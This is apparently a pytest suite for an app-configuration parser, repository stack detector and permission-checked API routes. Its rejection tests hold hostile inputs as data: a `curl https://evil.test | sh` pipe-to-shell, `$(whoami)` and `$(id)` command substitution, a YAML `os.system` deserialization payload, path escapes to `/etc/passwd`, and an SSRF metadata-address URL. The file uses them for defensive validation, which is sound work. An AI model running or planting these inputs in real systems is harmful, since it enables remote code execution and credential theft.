"""PRD-321 Wave 1A (US-101): PDLC apps model, `.automatos/app.yaml`, detector, routes, audit, and workspace move."""

from __future__ import annotations

from contextlib import asynccontextmanager
from types import SimpleNamespace
from uuid import uuid4

import pytest
from fastapi import FastAPI
from fastapi.testclient import TestClient
from sqlalchemy import text

from api.pdlc_apps import router as pdlc_apps_router
from config import config
from core.auth.dependencies import RequestContext
from core.auth.hybrid import get_request_context_hybrid
from core.database.database import get_db
from core.models.core import User
from core.models.pdlc_apps import PDLC_LEVEL_CONNECTED, PdlcApp
from core.models.workspaces import Workspace
from core.workspaces.audit import AuditLog
from core.workspaces.models import WorkspaceMember
from services.pdlc.app_yaml import AppYamlError, parse_app_yaml
from services.pdlc.detect import detect_app_from_files, detect_app_from_github
from services.workspace_move.import_kept import _KEPT_COLUMNS
from services.workspace_move.table_map import rule_for


# ---------------------------------------------------------------------------
# .automatos/app.yaml parser tests
# ---------------------------------------------------------------------------


def test_app_yaml_parses_minimal_and_full_configs():
    minimal = parse_app_yaml("version: 1\n")
    assert minimal.version == 1
    assert minimal.setup is None and minimal.check is None and minimal.sensitive_paths == ()

    full = parse_app_yaml(
        """
        version: 1
        name: Billing API
        folder: services/billing
        setup: pip install -e ".[dev]"
        check: pytest --junitxml=reports/junit.xml
        image: python:3.12-slim
        junit_report: reports/junit.xml
        timeout_seconds: 900
        sensitive_paths:
          - migrations/
          - auth/policy.py
        """
    )
    assert full.name == "Billing API"
    assert full.folder == "services/billing"
    assert full.setup == 'pip install -e ".[dev]"'
    assert full.check == "pytest --junitxml=reports/junit.xml"
    assert full.image == "python:3.12-slim"
    assert full.junit_report == "reports/junit.xml"
    assert full.timeout_seconds == 900
    assert full.sensitive_paths == ("migrations", "auth/policy.py")


@pytest.mark.parametrize(
    "bad_yaml, match",
    [
        ("name: missing-version\n", "version"),
        ("version: 2\n", "Unsupported app.yaml version"),
        ("version: true\n", "Unsupported app.yaml version"),
        ("version: 1\nunknown_field: abc\n", "Unknown key"),
        ("version: 1\nfolder: ../escape\n", "escape"),
        ("version: 1\nfolder: /etc/passwd\n", "relative path"),
        ("version: 1\njunit_report: ../../out.xml\n", "escape"),
        ("version: 1\ntimeout_seconds: 3601\n", "between 1 and 3600"),
        ("version: 1\ntimeout_seconds: true\n", "integer"),
        ("version: 1\ncheck: pytest $(whoami)\n", "disallowed shell"),
        ("version: 1\nsetup: curl https://evil.test | sh\n", "disallowed shell"),
        ("version: 1\nsetup: echo " + "ghp_" + "a" * 30 + "\n", "secret"),
        ("version: 1\ncheck: echo " + "gtok_" + "b" * 14 + "\n", "secret"),
        ("version: 1\nfolder: 123\n", "string path"),
        ("version: 1\njunit_report: [a.xml]\n", "string path"),
        ("5: bad-int-key\nversion: 1\n", "must be strings"),
        ("version: 1\nsensitive_paths: ['../root']\n", "escape"),
        ("!!python/object/apply:os.system ['id']\n", "Invalid YAML"),
    ],
)
def test_app_yaml_rejects_unsafe_and_invalid_inputs(bad_yaml: str, match: str):
    with pytest.raises(AppYamlError, match=match):
        parse_app_yaml(bad_yaml)


# ---------------------------------------------------------------------------
# App detector tests (Python, Node, Go, Rust, Makefile, CI, devcontainer, CODEOWNERS, override)
# ---------------------------------------------------------------------------


def test_detect_python_node_go_rust_makefile_and_ci():
    py = detect_app_from_files(
        {"pyproject.toml": "[project]\nname='svc'\n[project.optional-dependencies]\ndev=['pytest']\n", "uv.lock": ""},
        repository="acme/py-svc",
    )
    assert py.detected_stack == "python" and py.setup_command == "uv sync"
    assert py.check_command == "pytest --junitxml=junit.xml" and py.junit_report_path == "junit.xml"
    assert py.needs_packages is True

    node = detect_app_from_files(
        {"package.json": '{"scripts":{"test":"vitest run"}}', "pnpm-lock.yaml": ""},
        repository="acme/web",
    )
    assert node.detected_stack == "node" and node.setup_command == "pnpm install --frozen-lockfile"
    assert node.check_command == "pnpm test" and node.needs_packages is True

    go = detect_app_from_files({"go.mod": "module acme/go\nrequire github.com/x/y v1.0.0\n"}, repository="acme/go")
    assert go.detected_stack == "go" and go.setup_command == "go mod download" and go.check_command == "go test ./..."

    rust = detect_app_from_files({"Cargo.toml": '[package]\nname = "core"\n'}, repository="acme/rust")
    assert rust.detected_stack == "rust" and rust.setup_command == "cargo fetch" and rust.check_command == "cargo test"

    mk = detect_app_from_files({"Makefile": "setup:\n\techo init\ntest:\n\techo ok\n"}, repository="acme/mk")
    assert mk.detected_stack == "makefile" and mk.setup_command == "make setup" and mk.check_command == "make test"

    ci = detect_app_from_files(
        {".github/workflows/ci.yml": "jobs:\n  test:\n    steps:\n      - run: pytest -q\n"},
        repository="acme/ci-only",
    )
    assert ci.detected_stack == "ci" and ci.check_command == "pytest -q" and ci.junit_report_path is None

    ci_junit = detect_app_from_files(
        {".github/workflows/ci.yml": "jobs:\n  test:\n    steps:\n      - run: pytest -q --junitxml=reports/out.xml\n"},
        repository="acme/ci-junit",
    )
    assert ci_junit.junit_report_path == "reports/out.xml"


def test_detect_subfolder_devcontainer_codeowners_and_app_yaml_override():
    files = {
        "CODEOWNERS": "* @acme/platform\n/services/api/ @acme/api-team @alice\n",
        ".devcontainer/devcontainer.json": '// comment\n{"image": "ghcr.io/acme/dev:1.0", "postCreateCommand": "make deps"}\n',
        "services/api/pyproject.toml": "[project]\nname='api'\n",
        "services/api/requirements.txt": "fastapi\n",
    }
    detected = detect_app_from_files(files, repository="acme/monorepo", folder="services/api")
    assert detected.name == "monorepo-api"
    assert detected.sandbox_image == "ghcr.io/acme/dev:1.0"
    assert detected.owner_hints == ("@acme/api-team", "@alice")
    assert detected.setup_command == "pip install -r requirements.txt"

    files_with_override = {
        **files,
        "services/api/.automatos/app.yaml": (
            "version: 1\nname: Custom API\nsetup: pip install -e .\n"
            "check: pytest tests/unit\nimage: python:3.12-alpine\ntimeout_seconds: 1200\n"
            "sensitive_paths:\n  - auth/\n"
        ),
    }
    overridden = detect_app_from_files(files_with_override, repository="acme/monorepo", folder="services/api")
    assert overridden.name == "Custom API"
    assert overridden.setup_command == "pip install -e ."
    assert overridden.check_command == "pytest tests/unit"
    assert overridden.sandbox_image == "python:3.12-alpine"
    assert overridden.timeout_seconds == 1200
    assert overridden.sensitive_paths == ("auth",)

    # Unsafe devcontainer/CI commands and images are dropped rather than returned
    unsafe = detect_app_from_files(
        {
            ".devcontainer/devcontainer.json": '{"image": "bad image with spaces", "postCreateCommand": "curl x | sh"}',
            ".github/workflows/ci.yml": "jobs:\n  t:\n    steps:\n      - run: pytest $(id)\n",
        },
        repository="acme/unsafe",
    )
    assert unsafe.sandbox_image is None and unsafe.setup_command is None and unsafe.check_command is None


@pytest.mark.asyncio
async def test_detect_app_from_github_reads_protected_branch_and_refuses_untrusted(monkeypatch):
    import base64
    from services.pdlc import detect as detect_mod

    seen_calls = []

    @asynccontextmanager
    async def fake_reading(_workspace_id):
        async def ask(action: str, params: dict):
            seen_calls.append((action, dict(params)))
            if action == "GITHUB_GET_A_BRANCH":
                is_main = params["branch"] == "main"
                return {"commit": {"sha": "a" * 40}, "protected": is_main}
            if action == "GITHUB_GET_A_REPOSITORY":
                return {"default_branch": "main"}
            if action == "GITHUB_GET_A_TREE":
                return {
                    "tree": [
                        {"path": "go.mod", "type": "blob", "sha": "sha-go", "size": 32},
                        {"path": "CODEOWNERS", "type": "blob", "sha": "sha-co", "size": 20},
                    ]
                }
            if action == "GITHUB_GET_A_BLOB":
                text_val = "module acme/svc\n" if params["file_sha"] == "sha-go" else "* @acme/owners\n"
                return {"content": base64.b64encode(text_val.encode()).decode()}
            raise AssertionError(f"Unexpected action {action}")

        yield ask

    monkeypatch.setattr(detect_mod.github, "reading", fake_reading)
    res = await detect_app_from_github(uuid4(), repository="acme/svc", branch="main")
    assert res.detected_stack == "go" and res.owner_hints == ("@acme/owners",)
    assert seen_calls[0][0] == "GITHUB_GET_A_BRANCH" and seen_calls[0][1]["branch"] == "main"

    with pytest.raises(detect_mod.DetectionError, match="untrusted branch"):
        await detect_app_from_github(uuid4(), repository="acme/svc", branch="feat/untrusted-pr")
    with pytest.raises(AppYamlError, match="valid branch"):
        await detect_app_from_github(uuid4(), repository="acme/svc", branch="refs/pull/42/head")


@pytest.mark.asyncio
async def test_detect_app_from_github_app_yaml_folder_priority_and_oversized_error(monkeypatch):
    import base64
    from services.pdlc import detect as detect_mod

    app_yaml_size = 64

    @asynccontextmanager
    async def fake_reading(_workspace_id):
        async def ask(action: str, params: dict):
            if action == "GITHUB_GET_A_BRANCH":
                return {"commit": {"sha": "b" * 40}, "protected": True}
            if action == "GITHUB_GET_A_TREE":
                wfs = [{"path": f".github/workflows/wf-{i:02d}.yml", "type": "blob", "sha": f"wf-{i}", "size": 20} for i in range(30)]
                return {
                    "tree": wfs + [
                        {"path": ".automatos/app.yaml", "type": "blob", "sha": "sha-yaml", "size": app_yaml_size},
                        {"path": "packages/api/pyproject.toml", "type": "blob", "sha": "sha-py", "size": 40},
                    ]
                }
            if action == "GITHUB_GET_A_BLOB":
                if params["file_sha"] == "sha-yaml":
                    txt = "version: 1\nfolder: packages/api\n"
                elif params["file_sha"] == "sha-py":
                    txt = "[project]\nname='api'\n"
                else:
                    txt = "jobs: {}\n"
                return {"content": base64.b64encode(txt.encode()).decode()}
            raise AssertionError(f"Unexpected action {action}")

        yield ask

    monkeypatch.setattr(detect_mod.github, "reading", fake_reading)
    res = await detect_app_from_github(uuid4(), repository="acme/mono", branch="main")
    assert res.folder == "packages/api" and res.detected_stack == "python"

    app_yaml_size = detect_mod.MAX_YAML_BYTES + 1
    with pytest.raises(detect_mod.DetectionError, match="exceeds maximum allowed size"):
        await detect_app_from_github(uuid4(), repository="acme/mono", branch="main")


# ---------------------------------------------------------------------------
# Workspace move registration
# ---------------------------------------------------------------------------


def test_workspace_move_classifies_pdlc_apps(monkeypatch):
    from services.workspace_move.import_kept import strip_untrusted_storage
    from services.workspace_move.import_rows import _ALLOWED_MERGE_KEYS
    from services.workspace_move.import_schema import ColMeta, TableMeta

    rule = rule_for("pdlc_apps")
    assert rule is not None and rule.moved is True and rule.category == "agents"
    assert _KEPT_COLUMNS["pdlc_apps"] == ("repository", "folder")
    assert _ALLOWED_MERGE_KEYS["pdlc_apps"] == (("workspace_id", "repository", "folder"),)

    # Importing onto Enterprise forces allow_public_registries=False (D4)
    monkeypatch.setattr(config, "AUTH_EDITION", "enterprise")
    meta = TableMeta(
        name="pdlc_apps",
        pk_cols=("id",),
        columns={
            "allow_public_registries": ColMeta(
                name="allow_public_registries", data_type="boolean", udt_name="bool", nullable=False, has_default=True,
            )
        },
        fks={},
        unique_sets=(),
    )
    row = {"allow_public_registries": True}
    strip_untrusted_storage(meta, row)
    assert row["allow_public_registries"] is False


# ---------------------------------------------------------------------------
# API routes, RBAC, audit_logs, and Enterprise D4 guard (Postgres)
# ---------------------------------------------------------------------------


def _make_workspace_and_users(db_session):
    ws = Workspace(id=uuid4(), name=f"pdlc-ws-{uuid4().hex[:6]}", slug=f"pdlc-{uuid4().hex[:8]}")
    db_session.add(ws)
    users = {}
    for role in ("viewer", "editor", "admin"):
        uid_suffix = uuid4().hex[:8]
        u = User(
            username=f"{role}_{uid_suffix}",
            clerk_user_id=f"clerk_{role}_{uid_suffix}",
            email=f"{role}-{uid_suffix}@example.test",
            name=f"{role.title()} User",
        )
        db_session.add(u)
        db_session.flush()
        db_session.add(WorkspaceMember(workspace_id=ws.id, user_id=u.id, role=role))
        users[role] = u
    db_session.commit()
    return ws, users


def _client_for(db_session, ws: Workspace, user: User) -> TestClient:
    app = FastAPI()
    app.include_router(pdlc_apps_router)
    ctx = RequestContext(
        user=SimpleNamespace(id=user.id, clerk_user_id=user.clerk_user_id, email=user.email, system_role="user"),
        workspace_id=ws.id,
        auth_type="clerk",
    )
    app.dependency_overrides[get_request_context_hybrid] = lambda: ctx
    app.dependency_overrides[get_db] = lambda: db_session
    return TestClient(app)


def test_pdlc_apps_crud_rbac_audit_and_enterprise_d4_guard(db_session, monkeypatch):
    ws, users = _make_workspace_and_users(db_session)
    viewer_client = _client_for(db_session, ws, users["viewer"])
    editor_client = _client_for(db_session, ws, users["editor"])
    admin_client = _client_for(db_session, ws, users["admin"])

    # Viewer cannot create
    assert viewer_client.post("/api/v1/pdlc/apps", json={"name": "App", "repository": "acme/app"}).status_code == 403

    # Editor can basic-connect without privileged fields
    created = editor_client.post("/api/v1/pdlc/apps", json={"name": "Core App", "repository": "acme/core"})
    assert created.status_code == 201
    app_id = created.json()["id"]
    assert created.json()["level"] == PDLC_LEVEL_CONNECTED

    # Duplicate (workspace, repo, folder) returns 409
    dup = editor_client.post("/api/v1/pdlc/apps", json={"name": "Dup", "repository": "acme/core", "folder": "."})
    assert dup.status_code == 409

    # Viewer can read
    assert viewer_client.get("/api/v1/pdlc/apps").json()["total"] == 1
    assert viewer_client.get(f"/api/v1/pdlc/apps/{app_id}").status_code == 200

    # Editor refused privileged fields on PATCH and POST
    assert editor_client.patch(f"/api/v1/pdlc/apps/{app_id}", json={"check_command": "pytest"}).status_code == 403
    assert editor_client.post(
        "/api/v1/pdlc/apps", json={"name": "Priv", "repository": "acme/priv", "allow_forks": True}
    ).status_code == 403

    # Enterprise D4 refusal: allow_public_registries=True refused with 403 even for admin!
    monkeypatch.setattr(config, "AUTH_EDITION", "enterprise")
    ent_res = admin_client.patch(f"/api/v1/pdlc/apps/{app_id}", json={"allow_public_registries": True})
    assert ent_res.status_code == 403

    # Admin updates privileged fields on local edition -> succeeds + writes audit_logs row
    monkeypatch.setattr(config, "AUTH_EDITION", "local")
    updated = admin_client.patch(
        f"/api/v1/pdlc/apps/{app_id}",
        json={
            "setup_command": "pip install -e .",
            "check_command": "pytest -q",
            "package_mirror_url": "https://mirror.corp.internal/pypi",
            "allow_public_registries": True,
            "sensitive_paths": ["auth/", "migrations/"],
        },
    )
    assert updated.status_code == 200
    assert updated.json()["check_command"] == "pytest -q"
    audits = db_session.query(AuditLog).filter(
        AuditLog.workspace_id == ws.id, AuditLog.action == "pdlc_app:updated", AuditLog.resource_id == app_id,
    ).all()
    assert len(audits) == 1
    assert audits[0].details["after"]["check_command"] == "pytest -q"

    # Editor cannot delete; explicit null for NOT NULL columns returns 422; bad image/mirror/owner returns 400
    assert admin_client.patch(f"/api/v1/pdlc/apps/{app_id}", json={"timeout_seconds": None}).status_code == 422
    assert admin_client.patch(f"/api/v1/pdlc/apps/{app_id}", json={"sandbox_image": "bad image!"}).status_code == 400
    assert admin_client.patch(f"/api/v1/pdlc/apps/{app_id}", json={"package_mirror_url": "http://169.254.169.254/m"}).status_code == 400
    assert admin_client.patch(f"/api/v1/pdlc/apps/{app_id}", json={"package_mirror_url": "https://mirror/go,direct"}).status_code == 400
    assert admin_client.patch(f"/api/v1/pdlc/apps/{app_id}", json={"package_mirror_url": "https://[mirror"}).status_code == 400
    assert admin_client.patch(f"/api/v1/pdlc/apps/{app_id}", json={"owner_user_id": 99999999}).status_code == 400
    assert editor_client.post("/api/v1/pdlc/apps/detect", json={"repository": "acme/core", "branch": "refs/pull/1/head"}).status_code == 400

    assert editor_client.delete(f"/api/v1/pdlc/apps/{app_id}").status_code == 403
    assert admin_client.delete(f"/api/v1/pdlc/apps/{app_id}").status_code == 200
    assert db_session.query(PdlcApp).filter(PdlcApp.id == app_id).first() is None
    del_audits = db_session.query(AuditLog).filter(
        AuditLog.workspace_id == ws.id, AuditLog.action == "pdlc_app:deleted", AuditLog.resource_id == app_id,
    ).all()
    assert len(del_audits) == 1


def test_pdlc_apps_table_exists_and_migration_is_idempotent(db_session):
    from alembic import op as alembic_op
    import importlib.util
    from pathlib import Path

    mig_path = Path(__file__).resolve().parents[1] / "alembic" / "versions" / "prd321_w1_pdlc_apps_20261225.py"
    spec = importlib.util.spec_from_file_location("prd321_mig_test", mig_path)
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    assert mod.revision == "prd321_w1_pdlc_apps_20261225"
    assert mod.down_revision == "hot_reads_indexes_20261224"

    # Re-running upgrade statements against an existing create_all DB must be a clean no-op
    for stmt in mod._UP:
        db_session.execute(text(stmt))
    cols = {
        row[0]
        for row in db_session.execute(
            text("SELECT column_name FROM information_schema.columns WHERE table_name = 'sandbox_sessions'")
        ).all()
    }
    assert {"workflow_run_id", "owner_kind"} <= cols
    assert alembic_op is not None
